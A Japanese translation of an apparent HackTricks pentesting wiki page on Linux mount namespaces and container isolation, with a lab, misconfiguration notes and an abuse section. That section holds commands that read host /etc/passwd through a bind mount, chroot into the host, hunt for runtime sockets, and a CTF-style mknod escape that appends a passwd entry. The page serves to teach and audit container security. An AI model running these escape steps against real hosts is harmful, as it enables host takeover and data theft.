# <span class="translation-source-anchor" id="mount-namespace"></span>マウント名前空間

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概要

マウント名前空間は、プロセスから見える**マウントテーブル**を制御します。ルートファイルシステム、バインドマウント、tmpfsマウント、procfsのビュー、sysfsの公開、そしてランタイム固有のさまざまな補助マウントは、すべてこのマウントテーブルを通じて表現されるため、これはコンテナ分離における最も重要な機能の一つです。2つのプロセスがどちらも`/`、`/proc`、`/sys`、または`/tmp`にアクセスしていても、それらのパスが何を指すかは、属しているマウント名前空間によって異なります。

コンテナセキュリティの観点では、マウント名前空間があることで、「きちんと準備されたアプリケーション用ファイルシステム」と「このプロセスがホストのファイルシステムを直接見たり、影響を与えたりできる状態」との違いが生まれることがよくあります。そのため、バインドマウント、`hostPath`ボリューム、特権を伴うマウント操作、書き込み可能な`/proc`や`/sys`の公開は、すべてこの名前空間に関わっています。

## <span class="translation-source-anchor" id="operation"></span>動作

ランタイムがコンテナを起動すると、通常は新しいマウント名前空間を作成し、コンテナ用のルートファイルシステムを準備し、必要に応じてprocfsやその他の補助ファイルシステムをマウントしたうえで、バインドマウント、tmpfsマウント、シークレット、ConfigMap、またはホストパスを追加します。そのプロセスが名前空間内で実行されると、見えるマウントの集合は、ホストのデフォルトのビューからほぼ切り離されます。ホストには実際の基盤となるファイルシステムが引き続き見えますが、コンテナに見えるのはランタイムがコンテナ用に組み立てたものです。

この仕組みは、ホストがすべてを管理し続けているにもかかわらず、コンテナに独自のルートファイルシステムがあると思わせることができるため、強力です。一方で、ランタイムが誤ったマウントを公開すると、プロセスがホストのリソースを突然見られるようになり、それらのリソースがほかのセキュリティ対策によって保護される想定がなされていない場合もあるため、危険でもあります。

## <span class="translation-source-anchor" id="lab"></span>実習

次のようにして、プライベートなマウント名前空間を作成できます。

```bash
sudo unshare --mount --fork bash
mount --make-rprivate /
mkdir -p /tmp/ns-lab
mount -t tmpfs tmpfs /tmp/ns-lab
mount | grep ns-lab
```

この名前空間の外で別のシェルを開き、マウントテーブルを調べると、tmpfsマウントが分離されたマウント名前空間内にのみ存在することがわかります。これは、マウント分離が抽象的な理論ではなく、カーネルがプロセスに文字どおり別のマウントテーブルを提示していることを示す、有用な実習です。
この名前空間の外で別のシェルを開き、マウントテーブルを調べると、tmpfsマウントは分離されたマウント名前空間内にのみ存在します。

コンテナ内では、簡単に比較すると次のようになります。

```bash
docker run --rm debian:stable-slim mount | head
docker run --rm -v /:/host debian:stable-slim mount | grep /host
```

2つ目の例は、ランタイムの設定によってファイルシステムの境界に大きな穴を開けることが、いかに簡単かを示しています。

## <span class="translation-source-anchor" id="runtime-usage"></span>ランタイムでの利用

Docker、Podman、containerdベースのスタック、CRI-Oは、いずれも通常のコンテナでプライベートなマウント名前空間に依存しています。Kubernetesも同じ仕組みを基盤として、ボリューム、投影されたシークレット、ConfigMap、`hostPath`マウントを実現しています。Incus/LXC環境もマウント名前空間に大きく依存しています。特に、システムコンテナはアプリケーションコンテナよりも、システム全体に近い豊富なファイルシステムを公開することが多いためです。

つまり、コンテナのファイルシステムに関する問題を調査する際、通常はDocker固有の問題だけを見ているわけではありません。ワークロードを起動したプラットフォームを介して表面化した、マウント名前空間とランタイム設定の問題を調べているのです。

## <span class="translation-source-anchor" id="misconfigurations"></span>設定ミス

最も明白で危険なミスは、バインドマウントを通じてホストのルートファイルシステムやその他の機密性の高いホストパスを公開することです。たとえば、`-v /:/host`や、Kubernetesにおける書き込み可能な`hostPath`などです。この時点で、問題はもはや「コンテナは何とかして脱出できるか？」ではなく、「ホスト上の有用なデータのうち、どれだけがすでに直接見えていて、書き込み可能なのか？」です。書き込み可能なホストのバインドマウントがあれば、あとはファイルの配置、chrootの実行、設定の変更、ランタイムソケットの探索を行うだけで、エクスプロイトが成立することも少なくありません。

もう一つよくある問題は、コンテナから見える安全なビューを迂回する形で、ホストの`/proc`や`/sys`を公開することです。これらのファイルシステムは通常のデータマウントではなく、カーネルやプロセスの状態にアクセスするためのインターフェースです。ワークロードがホスト側のものに直接アクセスできると、コンテナのハードニングを支える多くの前提が成り立たなくなります。

読み取り専用の保護も重要です。ルートファイルシステムを読み取り専用にしてもコンテナが自動的に安全になるわけではありませんが、攻撃者が作業に使える領域を大幅に減らし、永続化や補助バイナリの配置、設定の改ざんを難しくできます。反対に、書き込み可能なルートファイルシステムやホストのバインドマウントがあれば、攻撃者は次の手順に向けた準備を進められます。

## <span class="translation-source-anchor" id="abuse"></span>悪用

マウント名前空間が不適切に使われている場合、攻撃者はよく次の4つのいずれかを行います。コンテナの外部にとどめておくべきホストデータを**読み取る**。書き込み可能なバインドマウントを通じて**ホストの設定を変更する**。ケイパビリティとseccompの設定が許せば、**追加のリソースをマウントまたは再マウントする**。あるいは、コンテナプラットフォーム自体にさらなるアクセスを要求できる、**強力なソケットやランタイムの状態ディレクトリにアクセスする**。

コンテナからホストのファイルシステムがすでに見えている場合、セキュリティモデルはその時点で一変します。

ホストのバインドマウントが疑われる場合は、まず何が利用可能で、書き込み可能かどうかを確認します。

```bash
mount | grep -E ' /host| /mnt| /rootfs|bind'
find /host -maxdepth 2 -ls 2>/dev/null | head -n 50
touch /host/tmp/ht_test 2>/dev/null && echo "host write works"
```

ホストのルートファイルシステムが読み書き可能な状態でマウントされている場合、ホストへの直接アクセスは多くの場合、次のように簡単です。

```bash
ls -la /host
cat /host/etc/passwd | head
chroot /host /bin/bash 2>/dev/null || echo "chroot failed"
```

直接chrootするのではなく、特権のあるランタイムアクセスを狙う場合は、ソケットとランタイムの状態を列挙します。

```bash
find /host/run /host/var/run -maxdepth 2 -name '*.sock' 2>/dev/null
find /host -maxdepth 4 \( -name docker.sock -o -name containerd.sock -o -name crio.sock \) 2>/dev/null
```

`CAP_SYS_ADMIN`がある場合は、コンテナ内から新しいマウントを作成できるかどうかもテストします。

```bash
mkdir -p /tmp/m
mount -t tmpfs tmpfs /tmp/m 2>/dev/null && echo "tmpfs mount works"
mount -o bind /host /tmp/m 2>/dev/null && echo "bind mount works"
```

### <span class="translation-source-anchor" id="full-example-two-shell-mknod-pivot"></span>完全な例：2つのシェルを使った`mknod`による侵入

コンテナのrootユーザーがブロックデバイスを作成でき、ホストとコンテナで有用な形でユーザーIDが共有されており、さらに攻撃者がホスト上で低権限の足がかりをすでに得ている場合、より特殊な悪用経路が存在します。この状況では、コンテナは`/dev/sda`のようなデバイスノードを作成でき、ホスト上の低権限ユーザーは後から`/proc/<pid>/root/`を介して、対応するコンテナプロセスのデバイスノードを読み取れます。<sup>[[1]](#references)</sup>

コンテナ内:

```bash
cd /
mknod sda b 8 0
chmod 777 sda
echo 'augustus:x:1000:1000:augustus:/home/augustus:/bin/bash' >> /etc/passwd
/bin/sh
```

ホスト側で、コンテナシェルのPIDを特定した後、対応する低権限ユーザーとして:

```bash
ps -auxf | grep /bin/sh
grep -a 'HTB{' /proc/<pid>/root/sda
```

重要なのは、CTFで使われる特定の文字列を検索することではありません。`/proc/<pid>/root/`を介してマウント名前空間が公開されると、cgroupのデバイスポリシーによってコンテナ内での直接利用が阻止されていても、ホストユーザーがコンテナで作成されたデバイスノードを再利用できる場合がある、という点です。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>確認項目

これらのコマンドは、現在のプロセスが実際にどのようなファイルシステムを見ているかを確認するためのものです。ホスト由来のマウント、書き込み可能な機密パス、通常のアプリケーション用コンテナのルートファイルシステムよりも範囲が広そうなものを見つけるのが目的です。

```bash
mount                               # Simple mount table overview
findmnt                             # Structured mount tree with source and target
cat /proc/self/mountinfo | head -n 40   # Kernel-level mount details
```

注目すべき点：

- ホストからのバインドマウント、特に`/`、`/proc`、`/sys`、ランタイム状態ディレクトリ、ソケットの場所は、すぐに注目すべきです。
- 予期しない読み書き可能なマウントは、通常、多数の読み取り専用ヘルパーマウントよりも重要です。
- `mountinfo`は、あるパスが実際にホスト由来なのか、オーバーレイを基盤としているのかを確認するのに最適な場所であることがよくあります。

これらの確認により、**この名前空間でどのリソースが見えるか**、**そのうちどれがホスト由来か**、そして**どれが書き込み可能、またはセキュリティ上重要か**がわかります。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [コンテナが欺くとき：rootからの脱出とDockerの分離の破壊](https://www.kayssel.com/post/docker-security-2/)

{{#include ../../../../../banners/hacktricks-training.md}}
